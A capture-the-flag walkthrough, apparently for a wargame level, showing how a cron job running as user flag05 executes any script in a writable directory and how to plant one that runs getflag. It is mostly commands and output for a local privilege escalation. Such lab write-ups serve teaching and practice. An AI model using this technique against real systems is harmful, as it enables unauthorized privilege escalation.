## 🧩 Solution

### 1️⃣ Locate files owned by `flag05`

Search the system for files owned by `flag05`:

```bash id="l05a1"
find / -user flag05 2>/dev/null
```

You should find:

```id="l05a2"
/usr/sbin/openarenaserver
/rofs/usr/sbin/openarenaserver
```

The interesting file is `/usr/sbin/openarenaserver`.


### 2️⃣ Inspect the file permissions

```bash id="l05a3"
ls -la /usr/sbin/openarenaserver
```

Example output:

```id="l05a4"
-rwxr-+ 1 flag05 flag05 94 Mar  5  2016 /usr/sbin/openarenaserver
```

Observations:

* Owned by **`flag05`**
* Executable by **owner and group**
* As `level05`, you have permission to execute it


### 3️⃣ Read the script contents

```bash id="l05a5"
cat /usr/sbin/openarenaserver
```

Contents:

```bash id="l05a6"
#!/bin/sh

for i in /opt/openarenaserver/* ; do
    (ulimit -t 5; bash -x "$i")
    rm -f "$i"
done
```

### 🔍 What does this script do?

* Iterates over **every file** inside `/opt/openarenaserver/`
* Executes each file with `bash -x`
* Deletes the file afterward
* Runs as **`flag05`**

This means:
Anything placed in `/opt/openarenaserver/` will be executed with `flag05` privileges.


### 4️⃣ Identify how it’s triggered

Check mail for clues:

```bash id="l05a7"
cat /var/mail/level05
```

You’ll find a cron job:

```id="l05a8"
*/2 * * * * su -c "sh /usr/sbin/openarenaserver" - flag05
```

This confirms:

* The script runs **every 2 minutes**
* It runs as **`flag05`**
* It executes everything inside `/opt/openarenaserver/`

Perfect privilege escalation opportunity.


### 5️⃣ Exploit the vulnerability

Create a malicious script inside `/opt/openarenaserver/`:

```bash id="l05a9"
echo '/bin/getflag > /tmp/flag05' > /opt/openarenaserver/getflag05.sh
chmod +x /opt/openarenaserver/getflag05.sh
```

Now wait for the cron job to execute.

When `/usr/sbin/openarenaserver` runs:

* It executes your script as `flag05`
* It deletes the script
* It writes the flag output into `/tmp/flag05`


### 6️⃣ Retrieve the flag

```bash id="l05a10"
cat /tmp/flag05
```

Output:

```id="l05a11"
Check flag. Here is your token : <flag_token>
```

🎉 You have successfully executed `getflag` with **`flag05` privileges**.